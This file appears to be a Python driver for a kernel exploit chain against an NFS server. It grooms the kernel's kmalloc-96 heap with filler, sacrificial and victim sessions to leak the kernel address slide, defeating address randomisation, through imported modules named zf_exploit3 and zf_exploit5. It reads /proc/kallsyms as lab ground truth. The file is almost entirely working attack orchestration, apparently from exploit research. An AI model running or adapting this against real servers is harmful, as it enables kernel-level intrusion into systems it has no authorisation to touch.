#!/usr/bin/env python3
"""slide_chain3.py -- the hardened zero-oracle slide hunt (zf_exploit5).

Differences from slide_chain2.py (the measured 7/7 driver):
  * a saturating kmalloc-96 fill before the hunt (default 2048 x 42 slots),
  * CREATE_SESSION + one-op DESTROY before every victim session, so the
    victim's 42 slots always come from an all-free slab page,
  * discovery therefore only ever marks the victim's own slots (or a free
    chunk of a fresh page) -- no live kernel object can share that page,
  * the newest filler sessions are probed for a leaked MARKSEQ after every
    victim; a hit is logged and that filler session is simply never
    destroyed.

Correctness is still checked against /proc/kallsyms read *before*
zf_exploit5 (and thus zf_exploit3, which installs an audit hook) is imported;
the value is never fed to the vote.

usage: python3 slide_chain3.py [host] [port] [victims] [conns] [fill] [sac]
"""
import json
import os
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
VICTIMS = int(sys.argv[3]) if len(sys.argv) > 3 else 64
CONNS = int(sys.argv[4]) if len(sys.argv) > 4 else 64
FILL = int(sys.argv[5]) if len(sys.argv) > 5 else 2048
SAC = os.environ.get("SAC", "1") not in ("0", "no", "false")
GUARD = os.environ.get("GUARD", "1") not in ("0", "no", "false")
FIXDISC = os.environ.get("FIXDISC", "1") not in ("0", "no", "false")
VEH = int(os.environ.get("VEH", "16"))
MODE = (sys.argv[6] if len(sys.argv) > 6 else os.environ.get("MODE", "hunt"))


def truth_slide():
    """_text - KTEXT from kallsyms: lab ground truth, read before the import."""
    try:
        with open("/proc/kallsyms") as fh:
            for line in fh:
                a, _t, n = line.split()[:3]
                if n == "_text":
                    va = int(a, 16)
                    return (va - 0xFFFF_FFFF_8100_0000
                            if va >= 0xFFFF_FFFF_8100_0000 else None)
    except Exception:                                    # noqa: BLE001
        pass
    return None


TRUTH = truth_slide()

import chain2 as C2                                              # noqa: E402
import zf_exploit3 as Z                                          # noqa: E402
import zf_exploit5 as Z5                                         # noqa: E402


def log(msg=""):
    print(msg, flush=True)


class SlideOnly(Z5.SafeChain):
    pass


def main():
    log("[*] slide_chain3 %s:%d victims=%d conns=%d fill=%d sacrifice=%s "
        "guard=%s fixdisc=%s mode=%s ; kallsyms _text -> slide=%s"
        % (HOST, PORT, VICTIMS, CONNS, FILL, SAC, GUARD, FIXDISC, MODE,
           ("%#x" % TRUTH) if TRUTH is not None else "?"))
    p = Z.make_params(HOST, PORT, slide_victims=VICTIMS,
                      slide_groom_conns=0, slide_groom_filps=0,
                      slide_agree=2, slide_profile="default",
                      slide_blind=False, victim_slots=42,
                      nfsd_threads=256, temp_conn_cap=20,
                      vehicle_slots=VEH)
    p.slide_victim_conns = CONNS
    ch = SlideOnly(p, fill=FILL, sacrifice=SAC, guard=GUARD, fix=FIXDISC)
    t0 = time.time()
    smoke = None
    try:
        ch.p0()
        if MODE == "p1":
            ch.fill96(why="before the P1/P6 smoke")
            found = ch.p1_victim(0)
            veh = ch.new_vehicle("smoke")
            smoke = dict(p1_pairs=found, vehicle_pairs=len(veh.pairs))
            log("[=] P1/P6 smoke: %s" % smoke)
        elif MODE == "full":
            ch.slide_hunt()
            found = ch.p1_victim(0)
            veh = ch.new_vehicle("smoke")
            smoke = dict(p1_pairs=found, vehicle_pairs=len(veh.pairs))
            log("[=] hunt + P1/P6: slide=%s %s"
                % (("%#x" % ch.slide) if ch.slide is not None else None, smoke))
        else:
            ch.slide_hunt()
        rc = 0
    except Exception as exc:                                    # noqa: BLE001
        rc = 1
        log("[!] ABORT: %r" % (exc,))
        ch.rd["error"] = repr(exc)
    finally:
        try:
            ch.disarm_all(quiet=True)
        except Exception:                                       # noqa: BLE001
            pass
        try:
            ch.cn.t.close()
        except Exception:                                       # noqa: BLE001
            pass
    got = ch.slide
    ok = got is not None and TRUTH is not None and got == TRUTH
    ph5 = ch.rd.get("phases", {}).get("5") or {}
    out = dict(truth=("%#x" % TRUTH) if TRUTH is not None else None,
               slide=("%#x" % got) if got is not None else None, correct=ok,
               pass_=ch.rd.get("pass_"), error=ch.rd.get("error"),
               accepts=ph5.get("accepts"), windows=ph5.get("windows"),
               victims=ch.slide_victims_done, groom_conns=ch.slide_conns_done,
               fill=len(ch.fill_sids), sacrifices=ch.sacrifices,
               guards=len(ch.guard_sids), sacrifice_fail=ch.sacrifice_fail,
               fix=FIXDISC,
               filler_marks=ch.filler_marks, filler_probes=ch.filler_probes,
               marks=ch.marks, pairs=sum(len(v) for v in ch.pairs.values()),
               smoke=smoke, mode=MODE,
               seconds=round(time.time() - t0, 2), rpc=ch.rd.get("rpc"))
    log("[=] %s" % json.dumps(out, sort_keys=True))
    with open("slide_chain3_out.json", "w") as fh:
        json.dump(out, fh, indent=1)
    return 0 if ok else 5


if __name__ == "__main__":
    sys.exit(main())
